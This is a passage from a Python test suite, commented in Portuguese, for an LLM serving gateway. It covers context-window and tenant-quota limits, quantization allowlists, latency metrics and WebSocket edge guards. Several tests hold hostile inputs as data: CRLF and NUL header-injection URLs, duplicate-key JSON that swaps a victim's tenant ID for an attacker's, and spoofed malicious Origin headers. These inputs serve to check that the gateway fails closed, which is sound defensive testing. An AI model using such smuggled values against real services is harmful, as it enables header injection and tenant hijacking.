            await tts.aclose()

        asyncio.run(_close_all())


def test_serving_gateway_enforces_kv_context_budget_multiturn_quota_and_quantization_allowlist() -> (
    None
):
    """Teste consumidor Stage 3: janela KV/contexto, cota multi-turn O(N) e allowlist de quantização."""
    # 1) Contrato fechado F0.1 em ServingStreamRequest
    with pytest.raises(ValidationError):
        ServingStreamRequest(
            tenant_id="t-s3",
            model="qwen2.5",
            prompt="Teste limite",
            max_context_tokens=128,
            max_tokens=128,
        )

    with pytest.raises(ValidationError):
        ServingStreamRequest(
            tenant_id="t-s3",
            model="qwen2.5",
            prompt="Teste limite",
            max_context_tokens=128,
            max_tokens=32_768,
        )

    with pytest.raises(ValidationError):
        ServingStreamRequest(
            tenant_id="t-s3",
            model="qwen2.5",
            prompt="Teste quantizacao invalida",
            quantization="arbitrary-unvalidated-!@#",  # type: ignore[arg-type]
        )

    normalized_req = ServingStreamRequest(
        tenant_id="t-s3",
        model="qwen2.5",
        messages=[
            {"role": "system", "content": "A" * 400},
            {"role": "user", "content": "B" * 400},
            {"role": "assistant", "content": "C" * 400},
            {"role": "user", "content": "ok"},
        ],
        quantization="q4_K_M",  # type: ignore[arg-type]
    )
    assert normalized_req.quantization == "q4_k_m"
    assert normalized_req.effective_query() == "ok"
    full_prompt = normalized_req.effective_prompt_text()
    assert "A" * 400 in full_prompt
    assert "B" * 400 in full_prompt
    assert "C" * 400 in full_prompt
    assert full_prompt.endswith("ok")

    # GatewayConfig também deve rejeitar default_quantization fora da allowlist.
    with pytest.raises(ValueError, match="default_quantization"):
        GatewayConfig(
            allow_insecure_unauthenticated=True,
            default_quantization="invalid-quant",  # type: ignore[arg-type]
        )

    async def _run() -> None:
        mock_client = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(
                    200,
                    content=_vllm_sse_bytes(["Usa ", "BLAKE3."]),
                )
            )
        )
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
                default_max_context_tokens=256,
                default_quantization="FP16",  # type: ignore[arg-type]
                tenant_token_budget_per_window=400,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )

        # Prompt multi-turn que estoura a janela KV (256 tokens) mas tem última mensagem minúscula ("ok")
        kv_overflow_messages = [
            {"role": "system", "content": "S" * 600},
            {"role": "user", "content": "U" * 600},
            {"role": "user", "content": "ok"},
        ]

        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://gateway.test"
        ) as client:
            # 2a) SSE: rejeita excesso de janela KV (estimated_input_tokens + max_tokens > 256) com 422 RFC 9457
            r_sse_kv = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "t-kv",
                    "model": "qwen2.5",
                    "messages": kv_overflow_messages,
                    "max_context_tokens": 256,
                    "max_tokens": 64,
                },
            )
            _assert_rfc9457_problem(
                r_sse_kv, expected_status=422, expected_code="context_window_exceeded"
            )

            # 2b) SSE: rejeita max_context_tokens acima do teto cfg.default_max_context_tokens
            r_sse_ceiling = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "t-kv",
                    "model": "qwen2.5",
                    "prompt": "Oi",
                    "max_context_tokens": 512,
                    "max_tokens": 32,
                },
            )
            _assert_rfc9457_problem(
                r_sse_ceiling, expected_status=422, expected_code="context_window_exceeded"
            )

            # 2c) SSE: rejeita divergência de quantization contra cfg.default_quantization ('fp16')
            r_sse_quant = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "t-kv",
                    "model": "qwen2.5",
                    "prompt": "Oi",
                    "quantization": "q4_k_m",
                    "max_context_tokens": 256,
                    "max_tokens": 32,
                },
            )
            _assert_rfc9457_problem(
                r_sse_quant, expected_status=422, expected_code="quantization_mismatch"
            )

            # 2d) Jobs: rejeita excesso de janela KV e divergência de quantização com 422 RFC 9457
            r_job_kv = await client.post(
                "/v1/serving/jobs",
                json={
                    "request": {
                        "tenant_id": "t-kv",
                        "model": "qwen2.5",
                        "messages": kv_overflow_messages,
                        "max_context_tokens": 256,
                        "max_tokens": 64,
                    }
                },
            )
            _assert_rfc9457_problem(
                r_job_kv, expected_status=422, expected_code="context_window_exceeded"
            )

            r_job_quant = await client.post(
                "/v1/serving/jobs",
                json={
                    "request": {
                        "tenant_id": "t-kv",
                        "model": "qwen2.5",
                        "prompt": "Oi",
                        "quantization": "int4",
                        "max_context_tokens": 256,
                        "max_tokens": 32,
                    }
                },
            )
            _assert_rfc9457_problem(
                r_job_quant, expected_status=422, expected_code="quantization_mismatch"
            )

            # 2e) Multi-turn quota accounting em SSE e Jobs: orçamento de 400 tokens
            # Prompt multi-turn cabe na janela KV (default_max_context_tokens=1024 neste app),
            # mas excede tenant_token_budget_per_window=200 mesmo com última mensagem "ok".
            app_quota = create_serving_gateway_app(
                GatewayConfig(
                    vllm_base_url="http://vllm.local",
                    citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                    allow_insecure_unauthenticated=True,
                    default_max_context_tokens=4096,
                    tenant_token_budget_per_window=200,
                ),
                upstream_client=mock_client,
                verifier=ArkheNativeCitationVerifier(),
                job_queue=InMemoryJobQueue(),
                run_background_worker=False,
            )
            multiturn_quota_messages = [
                {"role": "system", "content": "X" * 600},
                {"role": "user", "content": "Y" * 600},
                {"role": "assistant", "content": "Z" * 600},
                {"role": "user", "content": "ok"},
            ]
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=app_quota), base_url="http://gateway.test"
            ) as quota_client:
                r_sse_quota = await quota_client.post(
                    "/v1/serving/stream",
                    json={
                        "tenant_id": "t-multiturn-sse",
                        "model": "qwen2.5",
                        "messages": multiturn_quota_messages,
                        "max_tokens": 32,
                    },
                )
                _assert_rfc9457_problem(
                    r_sse_quota, expected_status=429, expected_code="tenant_token_budget_exceeded"
                )

                r_job_quota = await quota_client.post(
                    "/v1/serving/jobs",
                    json={
                        "request": {
                            "tenant_id": "t-multiturn-job",
                            "model": "qwen2.5",
                            "messages": multiturn_quota_messages,
                            "max_tokens": 32,
                        }
                    },
                )
                _assert_rfc9457_problem(
                    r_job_quota, expected_status=429, expected_code="tenant_token_budget_exceeded"
                )

            # 2f) Verifica métrica Prometheus de rejeições de contexto
            metrics_resp = await client.get("/metrics")
            assert metrics_resp.status_code == 200
            assert "arkhe_serving_context_limit_rejections_total" in metrics_resp.text

        # 3) WebSocket: rejeita KV overflow, quantization mismatch e multi-turn quota com error fail_closed + código 1008
        with TestClient(app) as ws_client:
            with ws_client.websocket_connect("/v1/serving/ws") as ws:
                ws.send_json(
                    {
                        "tenant_id": "t-ws-kv",
                        "model": "qwen2.5",
                        "messages": kv_overflow_messages,
                        "max_context_tokens": 256,
                        "max_tokens": 64,
                    }
                )
                err_kv = ws.receive_json()
                assert err_kv["event"] == "error"
                assert err_kv["error_code"] == "context_window_exceeded"
                assert err_kv["http_status"] == 422
                assert err_kv["fail_closed"] is True
                with pytest.raises(WebSocketDisconnect) as exc_kv:
                    ws.receive_json()
                assert exc_kv.value.code == 1008

            with ws_client.websocket_connect("/v1/serving/ws") as ws:
                ws.send_json(
                    {
                        "tenant_id": "t-ws-quant",
                        "model": "qwen2.5",
                        "prompt": "Oi",
                        "quantization": "int8",
                        "max_context_tokens": 256,
                        "max_tokens": 32,
                    }
                )
                err_q = ws.receive_json()
                assert err_q["event"] == "error"
                assert err_q["error_code"] == "quantization_mismatch"
                assert err_q["http_status"] == 422
                assert err_q["fail_closed"] is True
                with pytest.raises(WebSocketDisconnect) as exc_q:
                    ws.receive_json()
                assert exc_q.value.code == 1008

        app_ws_quota = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
                default_max_context_tokens=4096,
                tenant_token_budget_per_window=200,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )
        with TestClient(app_ws_quota) as ws_quota_client:
            with ws_quota_client.websocket_connect("/v1/serving/ws") as ws:
                ws.send_json(
                    {
                        "tenant_id": "t-ws-multiturn",
                        "model": "qwen2.5",
                        "messages": [
                            {"role": "system", "content": "X" * 600},
                            {"role": "user", "content": "Y" * 600},
                            {"role": "user", "content": "ok"},
                        ],
                        "max_tokens": 32,
                    }
                )
                err_quota = ws.receive_json()
                assert err_quota["event"] == "error"
                assert err_quota["error_code"] == "tenant_token_budget_exceeded"
                assert err_quota["http_status"] == 429
                assert err_quota["fail_closed"] is True
                with pytest.raises(WebSocketDisconnect) as exc_quota:
                    ws.receive_json()
                assert exc_quota.value.code == 1008

        await mock_client.aclose()

    asyncio.run(_run())


def test_serving_gateway_emits_ttft_and_tpot_metrics_in_sse_ws_and_prometheus() -> None:
    """Teste consumidor Stage 3: emite ttft_ms + tpot_ms em SSE/WS e histogramas Prometheus."""

    async def _run() -> None:
        mock_client = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(
                    200,
                    content=_vllm_sse_bytes(["Usa ", "BLAKE3 ", "verificado."]),
                )
            )
        )
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
                default_max_context_tokens=1024,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )

        valid_payload = {
            "tenant_id": "t-obs",
            "model": "qwen2.5",
            "prompt": "Qual algoritmo de hash?",
            "evidence": [{"id": "ev-1", "text": "Usa BLAKE3 verificado."}],
            "claims": [{"text": "Usa BLAKE3 verificado.", "evidence_id": "ev-1"}],
            "max_tokens": 64,
        }

        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://gateway.test"
        ) as client:
            # 1) SSE live mode
            r_sse = await client.post("/v1/serving/stream", json=valid_payload)
            assert r_sse.status_code == 200
            sse_events = _parse_sse_events(r_sse.text)
            sse_tokens = [e for e in sse_events if e["event"] == "token"]
            sse_done = [e for e in sse_events if e["event"] == "done"]
            assert len(sse_tokens) == 3
            assert sse_tokens[0]["ttft_ms"] >= 0.0
            assert sse_tokens[1]["tpot_ms"] >= 0.0
            assert len(sse_done) == 1
            assert sse_done[0]["ttft_ms"] >= 0.0
            assert sse_done[0]["tpot_ms"] >= 0.0

            # 2) SSE buffered mode
            r_buf = await client.post(
                "/v1/serving/stream",
                json={**valid_payload, "buffer_until_verified": True},
            )
            assert r_buf.status_code == 200
            buf_events = _parse_sse_events(r_buf.text)
            buf_done = [e for e in buf_events if e["event"] == "done"]
            assert len(buf_done) == 1
            assert buf_done[0]["ttft_ms"] >= 0.0
            assert buf_done[0]["tpot_ms"] >= 0.0

            # 3) Provoca 1 rejeição de contexto para popular arkhe_serving_context_limit_rejections_total
            r_rej = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "t-obs",
                    "model": "qwen2.5",
                    "prompt": "P" * 5000,
                    "max_context_tokens": 1024,
                    "max_tokens": 64,
                },
            )
            assert r_rej.status_code == 422

        # 4) WebSocket mode
        with TestClient(app) as ws_client:
            with ws_client.websocket_connect("/v1/serving/ws") as ws:
                ws.send_json(valid_payload)
                ws_events: list[dict[str, Any]] = []
                while True:
                    ev = ws.receive_json()
                    ws_events.append(ev)
                    if ev["event"] in {"done", "citation_rejected", "error"}:
                        break
            ws_tokens = [e for e in ws_events if e["event"] == "token"]
            ws_done = [e for e in ws_events if e["event"] == "done"]
            assert len(ws_tokens) == 3
            assert ws_tokens[0]["ttft_ms"] >= 0.0
            assert ws_tokens[1]["tpot_ms"] >= 0.0
            assert len(ws_done) == 1
            assert ws_done[0]["ttft_ms"] >= 0.0
            assert ws_done[0]["tpot_ms"] >= 0.0

        # 5) Prometheus /metrics expõe histogramas TTFT/TPOT e contador de rejeições de contexto
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://gateway.test"
        ) as client:
            m_resp = await client.get("/metrics")
            assert m_resp.status_code == 200
            body = m_resp.text
            assert "# TYPE arkhe_serving_ttft_seconds histogram" in body
            assert "arkhe_serving_ttft_seconds_bucket{" in body
            assert "arkhe_serving_ttft_seconds_count{" in body
            assert "# TYPE arkhe_serving_tpot_seconds histogram" in body
            assert "arkhe_serving_tpot_seconds_bucket{" in body
            assert "arkhe_serving_tpot_seconds_count{" in body
            assert "# TYPE arkhe_serving_context_limit_rejections_total counter" in body
            assert "arkhe_serving_context_limit_rejections_total{" in body

        await mock_client.aclose()

    asyncio.run(_run())


def test_serving_ws_rejects_cross_origin_handshake(monkeypatch: pytest.MonkeyPatch) -> None:
    """Rejeita handshake WebSocket cross-origin (1008) em /v1/serving/ws e /v1/serving/voice/ws, preservando loopback e clientes sem Origin."""
    upstream_calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal upstream_calls
        upstream_calls += 1
        return httpx.Response(200, content=_vllm_sse_bytes(["Usa BLAKE3."]))

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
            api_bearer_token="segredo-ws-origin",
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
        run_background_worker=False,
    )

    auth_headers = {"Authorization": "Bearer segredo-ws-origin"}

    with TestClient(app) as client:
        # 1) Cross-origin malicioso e origens inválidas são rejeitados antes do accept() com 1008.
        for bad_origin in (
            "https://evil.attacker.example",
            "http://localhost.evil.example",
            "null",
            "",
        ):
            for route in ("/v1/serving/ws", "/v1/serving/voice/ws"):
                with pytest.raises(WebSocketDisconnect) as exc_info:
                    with client.websocket_connect(
                        route,
                        headers={**auth_headers, "Origin": bad_origin},
                    ):
                        pass
                assert exc_info.value.code == 1008

        # 2) Modo padrão local aceita origens loopback normalizadas e clientes não-browser sem Origin.
        for ok_origin in (
            "http://127.0.0.1",
            "http://localhost:3000",
            "http://[::1]:5173",
            None,
        ):
            headers = dict(auth_headers)
            if ok_origin is not None:
                headers["Origin"] = ok_origin
            with client.websocket_connect("/v1/serving/ws", headers=headers) as ws:
                ws.send_json(
                    {
                        "tenant_id": "tenant-origin-ok",
                        "model": "qwen2.5",
                        "backend": "vllm",
                        "prompt": "Qual hash?",
                        "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                    }
                )
                done_evt = None
                for _ in range(4):
                    evt = ws.receive_json()
                    if evt["event"] == StreamEventType.DONE.value:
                        done_evt = evt
                        break
                assert done_evt is not None

    # 3) Allowlist explícita via ARKHE_SERVING_ALLOWED_WS_ORIGINS restringe apenas às origens listadas.
    monkeypatch.setenv(
        "ARKHE_SERVING_ALLOWED_WS_ORIGINS",
        "https://app.arkhe.example:443, https://studio.arkhe.example:8443",
    )
    cfg_env = GatewayConfig(
        vllm_base_url="http://vllm.local",
        citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
        api_bearer_token="segredo-ws-origin",
    )
    assert cfg_env.allowed_ws_origins == (
        "https://app.arkhe.example",
        "https://studio.arkhe.example:8443",
    )
    app_env = create_serving_gateway_app(
        cfg_env,
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
        run_background_worker=False,
    )
    with TestClient(app_env) as client_env:
        with pytest.raises(WebSocketDisconnect) as exc_loopback:
            with client_env.websocket_connect(
                "/v1/serving/ws",
                headers={**auth_headers, "Origin": "http://localhost:3000"},
            ):
                pass
        assert exc_loopback.value.code == 1008

        with client_env.websocket_connect(
            "/v1/serving/ws",
            headers={**auth_headers, "Origin": "https://app.arkhe.example"},
        ) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-origin-allowlist",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Qual hash?",
                    "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                }
            )
            events = [ws.receive_json() for _ in range(3)]
            assert events[-1]["event"] == StreamEventType.DONE.value

    assert upstream_calls == 5
    asyncio.run(mock_client.aclose())


def test_serving_ws_rejects_duplicate_json_keys_and_oversized_frame() -> None:
    """Garante JSON estrito (F0.1, sem chaves duplicadas) e limite de bytes (1009) em /v1/serving/ws e /v1/serving/voice/ws."""
    upstream_calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal upstream_calls
        upstream_calls += 1
        return httpx.Response(200, content=_vllm_sse_bytes(["Usa BLAKE3."]))

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
            api_bearer_token="segredo-ws-strict",
            max_ws_message_bytes=512,
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
        run_background_worker=False,
    )
    auth_headers = {"Authorization": "Bearer segredo-ws-strict"}

    duplicate_ws_payload = (
        '{"tenant_id":"victim","tenant_id":"attacker",'
        '"model":"qwen2.5","backend":"vllm","prompt":"Qual hash?",'
        '"evidence":[{"id":"ev-1","text":"Usa BLAKE3."}]}'
    )
    oversized_ws_payload = json.dumps(
        {
            "tenant_id": "tenant-big",
            "model": "qwen2.5",
            "backend": "vllm",
            "prompt": "A" * 600,
            "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
        }
    )

    with TestClient(app) as client:
        # 1) /v1/serving/ws rejeita chaves JSON duplicadas com erro 422 e fechamento 1003 sem chamar upstream.
        with client.websocket_connect("/v1/serving/ws", headers=auth_headers) as ws:
            ws.send_text(duplicate_ws_payload)
            err_evt = ws.receive_json()
            assert err_evt["event"] == StreamEventType.ERROR.value
            assert err_evt["http_status"] == 422
            assert err_evt["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_dup:
                ws.receive_json()
            assert exc_dup.value.code == 1003

        # 2) /v1/serving/ws rejeita frame acima de max_ws_message_bytes com erro 413 e fechamento 1009.
        with client.websocket_connect("/v1/serving/ws", headers=auth_headers) as ws:
            ws.send_text(oversized_ws_payload)
            err_evt = ws.receive_json()
            assert err_evt["event"] == StreamEventType.ERROR.value
            assert err_evt["http_status"] == 413
            assert err_evt["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_big:
                ws.receive_json()
            assert exc_big.value.code == 1009

        # 3) /v1/serving/voice/ws rejeita chaves duplicadas no handshake de sessão (422/1003).
        duplicate_voice_session = (
            '{"tenant_id":"victim","tenant_id":"attacker",'
            '"model":"qwen2.5","backend":"vllm","voice":"arkhe-pt-br-default",'
            '"language":"pt-BR","consent_scope":"voice.synthesis.explicit"}'
        )
        with client.websocket_connect("/v1/serving/voice/ws", headers=auth_headers) as ws:
            ws.send_text(duplicate_voice_session)
            err_evt = ws.receive_json()
            assert err_evt["event"] == VoiceEventType.ERROR.value
            assert err_evt["http_status"] == 422
            assert err_evt["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_v_dup:
                ws.receive_json()
            assert exc_v_dup.value.code == 1003

        # 4) /v1/serving/voice/ws rejeita frame oversized no loop de turno (413/1009).
        with client.websocket_connect("/v1/serving/voice/ws", headers=auth_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-voice-big",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "language": "pt-BR",
                }
            )
            ws.send_text(json.dumps({"event": "barge_in", "reason": "X" * 600}))
            err_evt = ws.receive_json()
            assert err_evt["event"] == VoiceEventType.ERROR.value
            assert err_evt["http_status"] == 413
            assert err_evt["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_v_big:
                ws.receive_json()
            assert exc_v_big.value.code == 1009

    assert upstream_calls == 0
    asyncio.run(mock_client.aclose())


def test_serving_ws_guard_enforces_origin_strict_json_schema_and_metrics() -> None:
    """Guarda de borda WS aplica Origin allowlist (1008), limite de frame (1009), JSON estrito (1003), schema fechado e métricas Prometheus."""
    from starlette.testclient import TestClient

    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/chat/completions":
            sse_body = (
                'data: {"choices":[{"delta":{"content":"BLAKE3 "}}]}\n\n'
                'data: {"choices":[{"delta":{"content":"validado."}}]}\n\n'
                "data: [DONE]\n\n"
            )
            return httpx.Response(
                200,
                headers={"content-type": "text/event-stream"},
                content=sse_body.encode("utf-8"),
            )
        return httpx.Response(404)

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    cfg = GatewayConfig(
        vllm_base_url="http://vllm.test",
        arkhe_ask_url="http://ask.test",
        citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
        api_bearer_token="ws-edge-secret",
        allowed_ws_origins=("https://app.arkhe.example",),
        max_ws_message_bytes=512,
        rate_limit_requests=60,
    )
    app = create_serving_gateway_app(
        config=cfg,
        upstream_client=mock_client,
        run_background_worker=False,
    )

    valid_headers = {
        "Authorization": "Bearer ws-edge-secret",
        "Origin": "https://app.arkhe.example",
    }
    evil_origin_headers = {
        "Authorization": "Bearer ws-edge-secret",
        "Origin": "https://evil.attacker.example",
    }
    missing_origin_headers = {
        "Authorization": "Bearer ws-edge-secret",
    }

    with TestClient(app) as client:
        # 1) Origin malicioso rejeitado fail-closed (1008) em /v1/serving/ws e /v1/serving/voice/ws
        with pytest.raises(WebSocketDisconnect) as exc_ws_evil:
            with client.websocket_connect("/v1/serving/ws", headers=evil_origin_headers):
                pass
        assert exc_ws_evil.value.code == 1008

        with pytest.raises(WebSocketDisconnect) as exc_ws_missing:
            with client.websocket_connect("/v1/serving/ws", headers=missing_origin_headers):
                pass
        assert exc_ws_missing.value.code == 1008

        with pytest.raises(WebSocketDisconnect) as exc_voice_evil:
            with client.websocket_connect("/v1/serving/voice/ws", headers=evil_origin_headers):
                pass
        assert exc_voice_evil.value.code == 1008

        # 2) Chave JSON duplicada rejeitada fail-closed (1003) em /v1/serving/ws
        with client.websocket_connect("/v1/serving/ws", headers=valid_headers) as ws:
            ws.send_text(
                '{"tenant_id":"t-dup","tenant_id":"t-hijack","model":"qwen2.5","prompt":"ola"}'
            )
            err = ws.receive_json()
            assert err["event"] == StreamEventType.ERROR.value
            assert err["error_code"] == "duplicate_json_key"
            assert err["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_dup:
                ws.receive_json()
            assert exc_dup.value.code == 1003

        # 3) Chave JSON duplicada rejeitada fail-closed (1003) em /v1/serving/voice/ws
        with client.websocket_connect("/v1/serving/voice/ws", headers=valid_headers) as ws:
            ws.send_text('{"tenant_id":"t-dup","tenant_id":"t-hijack","model":"qwen2.5"}')
            err = ws.receive_json()
            assert err["event"] == VoiceEventType.ERROR.value
            assert err["error_code"] == "duplicate_json_key"
            assert err["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_voice_dup:
                ws.receive_json()
            assert exc_voice_dup.value.code == 1003

        # 4) Campo extra proibido por ConfigDict(extra="forbid") rejeitado (1003) em /v1/serving/ws e /v1/serving/voice/ws
        with client.websocket_connect("/v1/serving/ws", headers=valid_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "t-extra",
                    "model": "qwen2.5",
                    "prompt": "ola",
                    "unknown_extra_field": True,
                }
            )
            err = ws.receive_json()
            assert err["event"] == StreamEventType.ERROR.value
            assert err["error_code"] == "invalid_request"
            assert err["http_status"] == 422
            assert err["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_extra:
                ws.receive_json()
            assert exc_extra.value.code == 1003

        with client.websocket_connect("/v1/serving/voice/ws", headers=valid_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "t-extra",
                    "model": "qwen2.5",
                    "unknown_extra_field": "nope",
                }
            )
            err = ws.receive_json()
            assert err["event"] == VoiceEventType.ERROR.value
            assert err["error_code"] == "invalid_voice_session"
            assert err["http_status"] == 422
            assert err["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_voice_extra:
                ws.receive_json()
            assert exc_voice_extra.value.code == 1003

        # 5) Frame acima de max_ws_message_bytes rejeitado (1009) em /v1/serving/ws e /v1/serving/voice/ws
        oversized_prompt = "A" * 1024
        with client.websocket_connect("/v1/serving/ws", headers=valid_headers) as ws:
            ws.send_text(
                json.dumps(
                    {
                        "tenant_id": "t-big",
                        "model": "qwen2.5",
                        "prompt": oversized_prompt,
                    }
                )
            )
            err = ws.receive_json()
            assert err["event"] == StreamEventType.ERROR.value
            assert err["error_code"] == "ws_frame_too_large"
            assert err["http_status"] == 413
            assert err["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_big:
                ws.receive_json()
            assert exc_big.value.code == 1009

        with client.websocket_connect("/v1/serving/voice/ws", headers=valid_headers) as ws:
            ws.send_text(
                json.dumps(
                    {
                        "tenant_id": "t-big",
                        "model": "qwen2.5",
                        "system_prompt": oversized_prompt,
                    }
                )
            )
            err = ws.receive_json()
            assert err["event"] == VoiceEventType.ERROR.value
            assert err["error_code"] == "ws_frame_too_large"
            assert err["http_status"] == 413
            assert err["fail_closed"] is True
            with pytest.raises(WebSocketDisconnect) as exc_voice_big:
                ws.receive_json()
            assert exc_voice_big.value.code == 1009

        # 6) Requisição válida com Origin permitido funciona normalmente
        with client.websocket_connect("/v1/serving/ws", headers=valid_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "t-ok",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Qual hash?",
                    "evidence": [{"id": "ev-1", "text": "BLAKE3 validado."}],
                }
            )
            events: list[dict[str, Any]] = []
            while True:
                ev = ws.receive_json()
                events.append(ev)
                if ev["event"] in {"done", "citation_rejected", "error"}:
                    break
            assert events[-1]["event"] == StreamEventType.DONE.value

        # 7) Endpoint /metrics expõe arkhe_serving_ws_rejections_total{route,reason}
        metrics_resp = client.get("/metrics")
        assert metrics_resp.status_code == 200
        body = metrics_resp.text
        assert "# TYPE arkhe_serving_ws_rejections_total counter" in body
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/ws",reason="origin_denied"} 2'
            in body
        )
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/ws",reason="duplicate_key"} 1'
            in body
        )
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/ws",reason="schema_invalid"} 1'
            in body
        )
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/ws",reason="frame_too_large"} 1'
            in body
        )
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/voice/ws",reason="origin_denied"} 1'
            in body
        )
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/voice/ws",reason="duplicate_key"} 1'
            in body
        )
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/voice/ws",reason="schema_invalid"} 1'
            in body
        )
        assert (
            'arkhe_serving_ws_rejections_total{route="/v1/serving/voice/ws",reason="frame_too_large"} 1'
            in body
        )

    asyncio.run(mock_client.aclose())


def test_f01_contracts_reject_url_control_chars_nonfinite_metrics_and_bool_numerics() -> None:
    """Testes negativos F0.1: rejeição fail-closed de CRLF/NUL/tab, Inf/NaN e bool em campos numéricos."""
    malicious_urls = (
        "http://127.0.0.1:8000\r\nX-Injected: 1",
        "http://127.0.0.1:8000\n/v1",
        "http://127.0.0.1:8000\r/v1",
        "http://127.0.0.1:8000\x00/v1",
        "http://127.0.0.1:8000\t/v1",
        "http://127.0.0.1:8000\x7f/v1",
        "http://127.0.0.1:8000\x01/v1",
        "http://127.0.0.1:8000/v1 /chat",
        "\r\nhttp://127.0.0.1:8000",
        "http://127.0.0.1:8000\n",
        "http://127.0.0.1:8000\x00",
        "http://127.0.0.1:8000\t",
    )
    for bad_url in malicious_urls:
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            validate_upstream_url(bad_url)

    for bad_cfg_url in (
        "http://127.0.0.1:8000\r\nX-Test: 1",
        "http://127.0.0.1:8000\x00",
        "http://127.0.0.1:8000\t/v1",
    ):
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            GatewayConfig(
                vllm_base_url=bad_cfg_url,
                allow_insecure_unauthenticated=True,
            )

    # StreamEvent deve rejeitar Inf/NaN e bool em ttft_ms / tpot_ms.
    for metric_field in ("ttft_ms", "tpot_ms"):
        for invalid_value in (float("inf"), float("-inf"), float("nan"), True, False):
            with pytest.raises(ValidationError):
                StreamEvent(
                    event=StreamEventType.TOKEN,
                    sequence=0,
                    delta="ok",
                    **{metric_field: invalid_value},
                )

    # ServingStreamRequest deve rejeitar bool em campos numéricos e Inf/NaN em floats.
    for bool_field, bool_value in (
        ("max_context_tokens", True),
        ("max_context_tokens", False),
        ("max_tokens", True),
        ("max_tokens", False),
        ("temperature", True),
        ("temperature", False),
        ("timeout_seconds", True),
        ("timeout_seconds", False),
    ):
        with pytest.raises(ValidationError, match="booleano"):
            ServingStreamRequest(
                tenant_id="t-f01",
                model="qwen2.5",
                prompt="teste",
                **{bool_field: bool_value},
            )

    for float_field in ("temperature", "timeout_seconds"):
        for nonfinite in (float("inf"), float("-inf"), float("nan")):
            with pytest.raises(ValidationError):
                ServingStreamRequest(
                    tenant_id="t-f01",
                    model="qwen2.5",
                    prompt="teste",
                    **{float_field: nonfinite},
                )

    # Controle positivo: entradas válidas continuam aceitas.
    assert validate_upstream_url("  http://127.0.0.1:8000/  ") == "http://127.0.0.1:8000"
    ok_event = StreamEvent(
        event=StreamEventType.TOKEN,
        sequence=1,
        delta="ok",
        ttft_ms=12.5,
        tpot_ms=3.2,
    )
    assert ok_event.ttft_ms == 12.5
    assert ok_event.tpot_ms == 3.2
